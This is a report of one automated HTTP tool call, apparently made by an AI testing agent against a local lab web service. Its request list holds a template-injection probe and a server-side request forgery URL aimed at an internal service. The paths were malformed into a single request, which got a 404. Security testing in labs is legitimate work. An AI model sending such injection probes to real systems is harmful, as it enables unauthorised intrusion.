# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: name_get_probe_and_app_routes
- **Call ID**: 3JOFmFC5TXpQGIPX46Npfk77d73

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32769
concurrent: 10
delay-seconds: 0
https: auto
max-body-size: 32768
method: GET
paths: \n/name/get\n/api/get\n/app/api/get\n/app/api/set\n/app/name/set\n/app/name\n/app/\n/app/api/\n/name/get?name={{7*7}}\n/api/set?url=http://flask_api:8081/script\n
redirect-times: 3
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 1
[info] Concurrency: 10, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/1] \n/name/get\n/api/get\n/app/api/get\n/app/api/set\n/app/name/set\n/app/name\n/app/\n/app/api/\n/name/get?name={{7*7}}\n/api/set?url=http://flask_api:8081/script\n -> Status: 404, Size: 555 bytes
[info] === Batch Request Summary ===
[info] Total: 1, Success: 1, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-700943079.txt
[info] === Batch HTTP Request Results ===
Total Requests: 1
Successful: 1
Filtered: 0
Errors: 0

--- Request #1 ---
Path: \n/name/get\n/api/get\n/app/api/get\n/app/api/set\n/app/name/set\n/app/name\n/app/\n/app/api/\n/name/get?name={{7*7}}\n/api/set?url=http://flask_api:8081/script\n
Status: 404
Size: 555 bytes
HTTPS: false
Response:
HTTP/1.1 404 Not Found
Server: nginx/1.31.1
Date: Fri, 04 Dec 2026 02:06:04 GMT
Content-Type: text/html
Connection: keep-alive
Content-Length: 555

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.31.1</center>
</body>
</html>
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->
<!-- a padding to disable MSIE and Chrome friendly error page -->



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      \n/name/get\n/api/get\n/app/api/get\n/app/api...   404      555       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
